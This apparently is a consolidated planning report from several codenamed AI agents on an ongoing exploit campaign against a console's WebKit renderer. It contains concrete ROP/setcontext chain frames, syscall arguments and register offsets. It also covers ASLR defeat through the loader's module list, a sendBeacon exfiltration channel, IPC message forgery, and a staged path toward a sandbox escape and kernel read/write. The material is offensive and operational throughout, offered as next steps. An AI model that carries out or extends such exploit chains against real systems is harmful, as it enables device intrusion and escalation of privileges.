#### 4. Ranking — and two outright drops
| # | Proposal | Verdict |
|---|---|---|
| 1 | **Capsicum** | Reformulate as zero-boot environ/module scan; **spend no boot** |
| 2 | **Chain-linker side effect** | Fold into a categorically-observable chain; **read back the written bytes before firing** |
| 3 | **Find IPC fd** | Highest ceiling: a malformed CoreIPC message → `MESSAGE_CHECK` → the UI process **immediately** terminates the connection = categorical, *fast* death signature. The only proposal with a real positive control |
| 4 | write fd 6–15 | **DROP** — same confounded class as write(1..5); the IPC test subsumes it |
| 5 | `shm_open` | **DROP** — name-based, and unobservable by construction without an fs oracle |

#### 5. Single best next experiment — Q198 (three frames, categorical outcomes)
```
F1: getpid()                (junk frame; zero args, always valid)
F2: poll(NULL, 0, 8000)     (rdi=0, rsi=0, rdx=8000 — tests pure arg delivery)
F3: kill(-1, SIGSTOP)       (rdi=-1 — tests cross-process reach)
```
Oracle = does a new BOOT beacon arrive within ~10 s, and is the screen frozen?

| Observation | Conclusion |
|---|---|
| BOOT ~2.5 s | linker or arg delivery broken → not "sandbox" |
| Screen frozen ~2.5 s | **linker + args + kill all work → first cross-process effect** |
| Alive at 8 s, then frozen | **linker + args + poll work → sleep primitive + ACE** |
| Alive 8 s, dies ~10.5 s | linker + args + poll OK, kill EPERM → signals blocked specifically |
| Alive >30 s | poll blocks; the 2.5 s death is a crash, not a watchdog |

Pre-flight, zero boots: beacon the three frames' raw bytes and confirm `gad/next/T374` and every ucontext field match intent. **Do not spend a boot on a linker you haven't read back.** Warn the operator: a freeze needs a power cycle to clear.

**Confidence:** 70% ≥1 new bit; 35% full freeze/ACE proof. **Kernel R/W odds ~10%** (UI escape ~15% × Prolapse-works ~60% × no-update ~80%). The 30 s + R/W + beacon state is a strong *userland* position and 0% of the way to a kernel bug. The realistic near-term deliverable is **a demonstrated renderer sandbox escape**, which is a legitimate result and the correct prerequisite.

---

## Running Tally

| Agent | #1 Recommendation | Confidence |
|---|---|---|
| HY4-FLASH | IPC-payload overwrite in live window (0 syscalls) | 72% |
| NEMOTRON | **`thr_new(455)` child-thread ROP** — multi-syscall, parent survives child fault | 70% |
| ICEMAN | **Two-name `shm_open` chain** — proves linker + shm namespace in 1 boot | 72% |
| SEAGLASS | **Free recon + `returnPC@es+0x08` restore test** | 85% (recon 97%) |
| DEEPSEEK | **Fix/prove the linker** — zero-boot `rva374` check, then `poll(10 s)` frame | 84% |
| FLINT | **SHM as persistent readout** (errno → SHM → next-boot read) | 72% |
| BIG-PICKLE | **Q198: getpid → poll(8 s) → kill(-1,SIGSTOP)** | 70% (35% ACE) |

## Consensus — Where All Seven Agree

| # | Point | Agents |
|---|---|---|
| 1 | **The 30 s no-chain window is the most important new datum.** No idle kill at ~2 s. | 7/7 |
| 2 | **Timing is a dead instrument.** 2.29–2.79 s cannot separate 1 from 2 frames. | 7/7 |
| 3 | **`sendBeacon` + arbitrary R/W is a real exfil channel** — it should be used *before* any chain. | 7/7 |
| 4 | **The chain linker is unproven and is the gate on everything that needs an argument.** | 7/7 |
| 5 | **Drop the blind fd 6–15 write sweep.** Q194's class was confounded; the IPC test subsumes it. | 6/7 (SEAGLASS #4, not drop) |
| 6 | **Drop `cap_getmode` as a boot.** 517 kills (NEMOTRON); no readout (ICEMAN); no userland footprint (BIG-PICKLE); only restricts (SEAGLASS). | 4/7 explicit, 0 dissent |
| 7 | **Nothing may be fired before its bytes are read back via beacon.** | 5/7 explicit |

## The Reframe — Three Independent Routes to the Same Conclusion

> **The 17 "dead ends" are probably not dead. They were all executed with invalid arguments.**

- **SEAGLASS (JSC layout):** `mc_rdi@+0x18`, `mc_rsi@+0x20`, `mc_rdx@+0x28` land on the CallFrame fields JSC rewrites — a frame placed where the trigger runs **cannot** carry our rdi/rsi/rdx.
- **DEEPSEEK (stub bytes):** `setcontext` reads the ucontext from **RDI**, and dispatch RDI is `GO`. Frame 1's arguments are therefore structurally JSC's, not ours.
- **BIG-PICKLE (consequence):** so `write(1..5)` ran `write(GO,…)` → EBADF; `nanosleep` → EFAULT; `socket` → EAFNOSUPPORT; `close(3)` → EBADF. Every argument-taking syscall in the dead-end list executed garbage.

**This single hypothesis explains every observation in the project.** It explains why zero-argument syscalls (`getpid`, `getppid`, `_exit`) always worked, why every argument-taking call "failed", why every socket type produced zero packets, why `nanosleep` appeared to be a no-op, and why `mprotect` appeared W^X-blocked.

**If it is right, then:**
- The "total network blockade" was never measured — `socket(AF_INET, …)` was called as `socket(GO, …)`.
- The "Capsicum hypothesis" has no evidence behind it.
- **Minimum viable chain is 2 frames**, not 1: frame 1 is the junk trigger frame, frame 2 carries our registers. Every multi-syscall plan is therefore blocked on the linker, and the linker is the whole game.

**The one experiment that discriminates this from the alternatives is a 2-frame chain whose frame 2 blocks for a long, measurable time.** DEEPSEEK and BIG-PICKLE proposed it independently and arrived at the same syscall: `poll`.

## Where They Still Disagree

| Question | Positions |
|---|---|
| **Is the linker working?** | DEEPSEEK: correct *if* `T374=setcontext`, but 84% Q197b proved nothing. ICEMAN: unknown, test it differentially. HY4: irrelevant, stop chaining. |
| **Is `T374` setcontext or sigreturn?** | DEEPSEEK: setcontext (dispatch rdi=GO forces it). Handoff: sigreturn(417). **Our own earlier notes: `GOT[374]=setcontext`, `GOT[415]=sigreturn` — the handoff's label is likely the error.** |
| **What kills the page at ~2.5 s?** | HY4 + SEAGLASS: our own crash → restart. SEAGLASS: no watchdog unless a clean restore still dies. Unresolved but testable. |
| **Chain or don't chain?** | HY4: don't. SEAGLASS: chain and return cleanly. NEMOTRON: chain in a child thread. BIG-PICKLE: chain properly in 2+ frames. |
| **Is `shm_open` worth a boot?** | FLINT #1 (9/10), ICEMAN #1–2, DEEPSEEK #2. HY4 #4. BIG-PICKLE **drop**. |

**Ranked by how much would change if resolved, the `T374` question is first** — and it costs zero boots.

## Merged Plan — Q198

### Step 0 — Zero boots, before touching the console

| # | Action | Who | Why |
|---|---|---|---|
| 0.1 | `rva374 = G374 − libkernel_base`; compare to `0x1c180` | DEEPSEEK | Settles setcontext vs sigreturn; if sigreturn, `lnk()` is rewritten before any boot |
| 0.2 | Read back `RFSP+0x400` / `+0x500` and beacon raw bytes | DEEPSEEK, BIG-PICKLE | Verify every ucontext field, `[gad,next,T374]`, `fsb@+0x2F0` — **never fire a chain you haven't read back** |
| 0.3 | Dump `es+0x00…+0x60`, `es+0xB0`, `+0xD8`, `+0x430`; locate `jR`, `VM`, `RFSP`; find `A` with `[A]==returnPC@es+0x08` | SEAGLASS | Free recon; the real return address was never actually read (`+0xB0` ≠ `+0x08`) |
| 0.4 | Walk rtld `obj_list` → every module base; read `_environ`/`argv` | BIG-PICKLE | **Total ASLR defeat** with no syscall; also the only honest sandbox-class signal |
| 0.5 | Render solid red; scan fixed RW for a run of the pixel dword; write one pixel from JS | BIG-PICKLE | Could yield a **visible-on-TV** cross-process oracle for free |

### Step 1 — One boot, the decisive test

**Recommended (2 frames — isolates the linker, never freezes the console):**
```
F1: getpid()               rax=20,  rdi/rsi/rdx = don't care (junk frame)
F2: poll(NULL,0,10000)     rax=209, rdi=0, rsi=0, rdx=10000
```
**Oracle: FIRING → BOOT delay.**
- **~10.5 s** → linker works, arguments land, sleep works ⇒ **the reframe is confirmed and every multi-syscall plan unblocks**
- **~2.5 s** → linker broken *or* poll blocked *or* external watchdog — disambiguate with the kill test below

**Follow-up (3 frames — categorical, human-visible):**
```
F1: getpid()   F2: poll(NULL,0,8000)   F3: kill(-1, SIGSTOP)
```
A **frozen screen with no boot** is proof of an executed cross-process syscall — the first genuine sandbox escape. Cost: a power cycle to clear, so run it only after Step 1's poll result is known.

> **Do not use `kill(getppid(), SIGSTOP)`.** `kill(-1,…)`/`kill(0,…)` take no pid, so no third frame and no PID discovery is needed. (BIG-PICKLE)

### Step 2 — Contingent

- **If the linker works:** `thr_new(455)` (NEMOTRON) becomes the multi-syscall amplifier; two-name shm (ICEMAN) and SHM readout (FLINT) become worth a boot each; IPC `MESSAGE_CHECK` (BIG-PICKLE) becomes a fast-death oracle.
- **If the linker is broken and `rva374` says setcontext:** the fault is frame 2 — `w6` truncation, missing `fsb`, overlapping region, or unset `mc_rsp` (DEEPSEEK's ordered suspect list).
- **If the linker is broken and `rva374` says sigreturn:** rewrite `lnk()` to put `T374` at `mc_rsp`, no `gad`.
- **If a clean poll chain still dies at ~2.5 s:** the killer is external (parent `ResponsivenessTimer`/`SIGKILL`); only sub-2 s output is possible, and HY4's no-chain plan becomes the main line.

### What Not To Do
- ❌ `cap_getmode` (kills / unreadable / no userland footprint)
- ❌ blind fd 6–15 writes (confounded class)
- ❌ following ASLR'd heap pointers without a same-boot readability check
- ❌ firing any chain whose bytes were not read back
- ❌ `shm_open` before the linker is proven
- ❌ reading `.text` (XOM)

## Vote

| Rank | Proposal | Support | Confidence |
|---|---|---|---|
| **1** | **Zero-boot verification (0.1–0.2) then the 2-frame `poll` test** | DEEPSEEK, BIG-PICKLE, SEAGLASS (0.3), HY4 (0.2) | **~75%** ≥1 definitive bit |
| 2 | Zero-boot recon block (0.3–0.5), no chain | SEAGLASS, BIG-PICKLE, HY4 | ~90% ≥1 bit |
| 3 | `kill(-1,SIGSTOP)` 3-frame | BIG-PICKLE | 35% ACE, 70% ≥1 bit |
| 4 | `thr_new(455)` child ROP | NEMOTRON | 70% (loader-only evidence) |
| 5 | Two-name `shm_open` | ICEMAN | 72% (needs linker) |
| 6 | IPC payload overwrite | HY4 | 72% (no linker needed) |
| 7 | SHM readout | FLINT | 72% (needs linker) |

**The merged plan is not a compromise — it is the intersection where every camp's evidence points the same way.** HY4 wants to stop chaining; the zero-boot block gets that. DEEPSEEK and BIG-PICKLE want the linker settled; `poll` does that in one boot. SEAGLASS wants `returnPC@+0x08` read; 0.3 does it for free. ICEMAN and FLINT want a persistence channel; both wait on Step 1 and are then cheap.

## Honest Assessment (BIG-PICKLE, unchallenged)

- **Kernel R/W: ~10%.** Decomposition: renderer→UI escape ≈15% (needs IPC forgery or a second bug; Prolapse supplies only the kernel half, *after* a sandbox escape) × Prolapse working on 14.10 ≈60% × console never updated ≈80%.
- The current state is a strong **userland** position and 0% of the way to a kernel bug — userland R/W does not help find a kernel vulnerability.
- The legitimate near-term deliverable is **a demonstrated renderer sandbox escape** (freeze proof or IPC-channel proof). Say so plainly if that is the goal; treat kernel R/W as a separate project.

---

## One-Line Answer

> **Read back the chain bytes and settle `T374` with a calculator, then fire exactly one 2-frame chain — `getpid` then `poll(10 s)`. If the reboot takes ~10.5 s, the linker works, the "sandbox" was an artifact of garbage arguments, and the project turns. If it takes ~2.5 s, the linker or the killer is the problem, and we finally know which.**
